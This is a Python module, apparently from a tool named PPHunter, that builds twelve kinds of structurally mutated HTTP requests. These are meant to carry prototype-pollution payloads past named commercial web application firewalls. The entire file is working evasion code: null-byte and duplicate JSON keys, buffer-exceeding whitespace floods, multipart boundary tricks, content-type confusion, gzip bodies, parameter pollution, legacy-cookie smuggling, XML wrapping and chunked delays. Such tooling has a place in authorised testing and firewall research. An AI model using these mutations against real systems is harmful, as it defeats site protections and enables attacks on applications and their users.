"""PPHunter — WAFFLED-derived structural mutations for WAF bypass.

This module implements 12 structural mutation strategies that bypass WAFs by
mutating HTTP request structure rather than the attack payload itself.

Research basis: WAFFLED (ACSAC 2025) — 1,207 confirmed bypasses across
Cloudflare, AWS WAF, Azure WAF, Google Cloud Armor, and ModSecurity.
"""

from __future__ import annotations

import gzip
import json
import re
import uuid
from dataclasses import dataclass, field
from typing import Any


@dataclass
class MutatedRequest:
    """A single structurally-mutated HTTP request candidate for WAF bypass."""
    strategy_id: str
    strategy_name: str
    method: str = "POST"
    url: str = ""
    headers: dict[str, str] = field(default_factory=dict)
    body: bytes | str = b""
    waf_target: str = "generic"
    framework_target: str = "all"
    bypass_category: str = "json_structural"
    description: str = ""


def json_null_byte_key(payload: dict) -> MutatedRequest:
    """
    WAFFLED JSON-01: Null byte inside JSON key string.
    WAF sees truncated key ("__pro") and misses the attack.
    Backend JSON parser ignores null bytes, sees full "__proto__".
    """
    raw = json.dumps(payload)
    mutated = raw.replace('"__proto__"', '"__pro\x00to__"')
    mutated = mutated.replace('"constructor"', '"con\x00structor"')
    return MutatedRequest(
        strategy_id="JSON-01",
        strategy_name="json_null_byte_key",
        headers={"Content-Type": "application/json"},
        body=mutated.encode(),
        bypass_category="json_structural",
        waf_target="generic",
        framework_target="express,flask,fastapi",
        description="Null byte in JSON key — WAF truncates at null, parser strips it",
    )


def json_duplicate_key(payload: dict) -> MutatedRequest:
    """
    WAFFLED JSON-02: JSON duplicate key confusion.
    JSON spec: duplicate keys are undefined. Most WAFs use FIRST occurrence.
    Most backends use LAST occurrence.
    Send benign __proto__ first (WAF inspects), malicious payload second (backend uses).
    """
    safe_decoy = json.dumps({"__proto__": {"safe_key": "safe_value"}})
    attack = json.dumps(payload)
    # Merge: strip outer braces and combine with comma
    combined = safe_decoy[:-1] + ", " + attack[1:]
    return MutatedRequest(
        strategy_id="JSON-02",
        strategy_name="json_duplicate_key",
        headers={"Content-Type": "application/json"},
        body=combined.encode(),
        bypass_category="json_structural",
        waf_target="aws_waf,azure_waf",
        framework_target="express,flask",
        description="Duplicate key — WAF uses first, backend uses last",
    )


def json_whitespace_flood(payload: dict) -> MutatedRequest:
    """
    WAFFLED JSON-03: Whitespace flood to exceed WAF inspection buffer limit.
    Some WAFs stop inspecting after N bytes. 8KB of whitespace pushes the
    payload past the inspection window. Backend parser has no such limit.
    """
    padding = " " * 8192
    raw = json.dumps(payload)
    flooded = raw.replace('{"', '{"' + padding, 1)
    return MutatedRequest(
        strategy_id="JSON-03",
        strategy_name="json_whitespace_flood",
        headers={"Content-Type": "application/json"},
        body=flooded.encode(),
        bypass_category="json_structural",
        waf_target="modsecurity,generic",
        framework_target="all",
        description="Whitespace flood — exceeds WAF inspection buffer limit",
    )


def multipart_boundary_continuation(payload: dict) -> MutatedRequest:
    """
    WAFFLED MULTI-01: RFC 2231 boundary continuation.
    Content-Type declares boundary="fake-boundary" but also boundary*1=true-boundary.
    WAF reads first boundary value (fake-boundary) and can't find payload markers.
    Backend RFC 2231 parser concatenates: fake-boundarytrue-boundary.
    Payload is between true-boundary delimiters — invisible to WAF.
    """
    payload_str = json.dumps(payload)
    body = (
        b"--fake-boundarytrue-boundary\r\n"
        b"Content-Disposition: form-data; name=\"data\"\r\n"
        b"Content-Type: application/json\r\n\r\n"
        + payload_str.encode()
        + b"\r\n--fake-boundarytrue-boundary--"
    )
    return MutatedRequest(
        strategy_id="MULTI-01",
        strategy_name="multipart_boundary_continuation",
        headers={
            "Content-Type": (
                "multipart/form-data; boundary=fake-boundary;\r\n"
                "\tboundary*1=true-boundary"
            )
        },
        body=body,
        bypass_category="multipart_boundary",
        waf_target="cloudflare,aws_waf",
        framework_target="express,flask,laravel",
        description="RFC 2231 boundary continuation — WAF reads fake-boundary, backend reads concatenation",
    )


def multipart_boundary_semicolon(payload: dict) -> MutatedRequest:
    """
    WAFFLED MULTI-02: Trailing semicolon on boundary parameter.
    Some WAFs fail to parse the boundary value when it ends with semicolon.
    Backend correctly finds boundary without the trailing semicolon.
    """
    boundary = "pphunter-boundary-" + uuid.uuid4().hex[:8]
    payload_str = json.dumps(payload)
    body = (
        f"--{boundary}\r\n"
        f"Content-Disposition: form-data; name=\"data\"\r\n"
        f"Content-Type: application/json\r\n\r\n"
        f"{payload_str}\r\n"
        f"--{boundary}--"
    ).encode()
    return MutatedRequest(
        strategy_id="MULTI-02",
        strategy_name="multipart_boundary_semicolon",
        headers={"Content-Type": f"multipart/form-data; boundary={boundary};"},
        body=body,
        bypass_category="multipart_boundary",
        waf_target="azure_waf,modsecurity",
        framework_target="all",
        description="Trailing semicolon on boundary — breaks WAF boundary detection",
    )


def multipart_tab_whitespace(payload: dict) -> MutatedRequest:
    """
    WAFFLED MULTI-03: Tab character instead of space in Content-Type header.
    RFC 2616/7230: tabs are valid whitespace in header values.
    Most WAFs match on literal space ("multipart/form-data; boundary=").
    Backend correctly parses with tab.
    """
    boundary = "pphunter-tab-" + uuid.uuid4().hex[:8]
    payload_str = json.dumps(payload)
    body = (
        f"--{boundary}\r\n"
        f"Content-Disposition: form-data; name=\"data\"\r\n\r\n"
        f"{payload_str}\r\n"
        f"--{boundary}--"
    ).encode()
    return MutatedRequest(
        strategy_id="MULTI-03",
        strategy_name="multipart_tab_whitespace",
        # Tab (\t) instead of space before boundary parameter
        headers={"Content-Type": f"multipart/form-data;\tboundary={boundary}"},
        body=body,
        bypass_category="multipart_whitespace",
        waf_target="cloudflare,imperva",
        framework_target="flask,django,laravel",
        description="Tab instead of space in Content-Type — WAF misses boundary, backend handles RFC-correctly",
    )


def content_type_confusion_text(payload: dict) -> MutatedRequest:
    """
    WAFFLED STRUCT-01: JSON body with text/plain Content-Type.
    WAF skips JSON inspection when Content-Type is text/plain.
    Backend (Express body-parser) tries to parse JSON regardless of Content-Type.
    """
    return MutatedRequest(
        strategy_id="STRUCT-01",
        strategy_name="content_type_text_plain",
        headers={"Content-Type": "text/plain"},
        body=json.dumps(payload).encode(),
        bypass_category="content_type_confusion",
        waf_target="aws_waf,azure_waf,modsecurity",
        framework_target="express",
        description="JSON body with text/plain — WAF skips JSON rules, Express parses anyway",
    )


def gzip_body_encoding(payload: dict) -> MutatedRequest:
    """
    WAFFLED STRUCT-02: Gzip-compressed request body.
    Some WAFs do not decompress bodies before inspection.
    Backend decompresses normally.
    """
    compressed = gzip.compress(json.dumps(payload).encode())
    return MutatedRequest(
        strategy_id="STRUCT-02",
        strategy_name="gzip_body_encoding",
        headers={
            "Content-Type": "application/json",
            "Content-Encoding": "gzip",
        },
        body=compressed,
        bypass_category="encoding_evasion",
        waf_target="modsecurity,generic",
        framework_target="express,flask",
        description="Gzip-compressed body — WAF may not decompress before inspection",
    )


def hpp_with_ct_switch(payload: dict) -> MutatedRequest:
    """
    WAFFLED STRUCT-03: HTTP Parameter Pollution with Content-Type switch.
    Send duplicate parameter — first with benign value, second with attack payload.
    Different WAF rule sets apply to form-encoded vs JSON.
    Backend uses merged or last value.
    """
    attack_value = json.dumps(payload)
    body = f"data=safe_value&data={attack_value}"
    return MutatedRequest(
        strategy_id="STRUCT-03",
        strategy_name="hpp_content_type_switch",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        body=body.encode(),
        bypass_category="parameter_pollution",
        waf_target="cloudflare,imperva",
        framework_target="express,flask,laravel",
        description="HPP with CT switch — duplicate param, form-encoded rules miss JSON attack",
    )


def phantom_version_cookie(payload: dict, existing_cookies: dict | None = None) -> MutatedRequest:
    """
    COOKIE-01: Phantom $Version cookie (PortSwigger December 2024).
    Inject $Version=1 before session cookie to enable RFC 2109 legacy mode.
    Legacy mode allows quoted-string values in cookies.
    Payload embedded in quoted cookie value passes WAF inspection.
    """
    existing_cookies = existing_cookies or {}
    payload_str = json.dumps(payload)
    cookie_header = f'$Version=1; pp_data="{payload_str}"'
    for name, value in existing_cookies.items():
        cookie_header += f"; {name}={value}"
    return MutatedRequest(
        strategy_id="COOKIE-01",
        strategy_name="phantom_version_cookie",
        headers={"Cookie": cookie_header},
        body=b"",
        bypass_category="cookie_confusion",
        waf_target="aws_waf,generic",
        framework_target="express,flask,rails",
        description="RFC 2109 legacy cookie mode — $Version switches parser, payload in quoted value",
    )


def xml_wrapper(payload: dict) -> MutatedRequest:
    """
    WAFFLED XML-01: XML CDATA wrapping for JSON payload.
    If backend accepts XML, wrapping JSON in XML CDATA section evades
    JSON-specific WAF rules.
    """
    payload_str = json.dumps(payload)
    xml_body = (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        "<request>\n"
        f"  <data><![CDATA[{payload_str}]]></data>\n"
        "</request>"
    )
    return MutatedRequest(
        strategy_id="XML-01",
        strategy_name="xml_cdata_wrapper",
        headers={"Content-Type": "application/xml"},
        body=xml_body.encode(),
        bypass_category="xml_structural",
        waf_target="azure_waf,modsecurity",
        framework_target="spring_boot,express",
        description="XML CDATA wrapping — JSON payload in XML CDATA section evades JSON-specific rules",
    )


def chunked_with_delay(payload: dict) -> MutatedRequest:
    """
    WAFFLED STRUCT-04: Chunked Transfer-Encoding with delay signal.
    Chunked encoding splits body across TCP chunks. WAFs with streaming
    inspection may time out. Backend reassembles before processing.
    The X-PPHunter-Chunk-Delay-Ms header signals the sender to add delays.
    """
    raw = json.dumps(payload)
    return MutatedRequest(
        strategy_id="STRUCT-04",
        strategy_name="chunked_transfer_delay",
        headers={
            "Content-Type": "application/json",
            "Transfer-Encoding": "chunked",
            "X-PPHunter-Chunk-Delay-Ms": "200",
        },
        body=raw.encode(),
        bypass_category="protocol_manipulation",
        waf_target="cloudflare,akamai",
        framework_target="all",
        description="Chunked transfer with delay — WAF streaming inspection timeout",
    )


class StructuralMutator:
    """
    Generates all 12 WAFFLED-derived structural mutations for a given payload
    and WAF profile. Each mutation preserves the payload content exactly while
    mutating the HTTP request structure.
    """

    ALL_STRATEGIES: list[tuple[str, callable]] = [
        ("json_null_byte_key", json_null_byte_key),
        ("json_duplicate_key", json_duplicate_key),
        ("json_whitespace_flood", json_whitespace_flood),
        ("multipart_boundary_continuation", multipart_boundary_continuation),
        ("multipart_boundary_semicolon", multipart_boundary_semicolon),
        ("multipart_tab_whitespace", multipart_tab_whitespace),
        ("content_type_confusion_text", content_type_confusion_text),
        ("gzip_body_encoding", gzip_body_encoding),
        ("hpp_with_ct_switch", hpp_with_ct_switch),
        ("phantom_version_cookie", phantom_version_cookie),
        ("xml_wrapper", xml_wrapper),
        ("chunked_with_delay", chunked_with_delay),
    ]

    def mutate(
        self,
        payload: dict,
        endpoint: str,
        waf_profile: Any = None,
        existing_cookies: dict | None = None,
    ) -> list[MutatedRequest]:
        """
        Generate all 12 structural mutations for the given payload.

        Args:
            payload: The attack payload dict (e.g. {"__proto__": {"key": "value"}})
            endpoint: Target URL for the mutation
            waf_profile: WAFProfile for targeted generation (optional)
            existing_cookies: Existing cookies for phantom_version_cookie strategy

        Returns:
            List of 12 MutatedRequest objects, one per strategy
        """
        results: list[MutatedRequest] = []

        for strategy_name, strategy_fn in self.ALL_STRATEGIES:
            if strategy_name == "phantom_version_cookie":
                mr = strategy_fn(payload, existing_cookies)
            else:
                mr = strategy_fn(payload)

            mr.url = endpoint
            results.append(mr)

        return results

    # Expose individual strategies as methods for direct access
    def json_null_byte_key(self, payload: dict) -> MutatedRequest:
        return json_null_byte_key(payload)

    def json_duplicate_key(self, payload: dict) -> MutatedRequest:
        return json_duplicate_key(payload)

    def json_whitespace_flood(self, payload: dict) -> MutatedRequest:
        return json_whitespace_flood(payload)

    def multipart_boundary_continuation(self, payload: dict) -> MutatedRequest:
        return multipart_boundary_continuation(payload)

    def multipart_boundary_semicolon(self, payload: dict) -> MutatedRequest:
        return multipart_boundary_semicolon(payload)

    def multipart_tab_whitespace(self, payload: dict) -> MutatedRequest:
        return multipart_tab_whitespace(payload)

    def content_type_confusion_text(self, payload: dict) -> MutatedRequest:
        return content_type_confusion_text(payload)

    def gzip_body_encoding(self, payload: dict) -> MutatedRequest:
        return gzip_body_encoding(payload)

    def hpp_with_ct_switch(self, payload: dict) -> MutatedRequest:
        return hpp_with_ct_switch(payload)

    def phantom_version_cookie(self, payload: dict, existing_cookies: dict | None = None) -> MutatedRequest:
        return phantom_version_cookie(payload, existing_cookies)

    def xml_wrapper(self, payload: dict) -> MutatedRequest:
        return xml_wrapper(payload)

    def chunked_with_delay(self, payload: dict) -> MutatedRequest:
        return chunked_with_delay(payload)
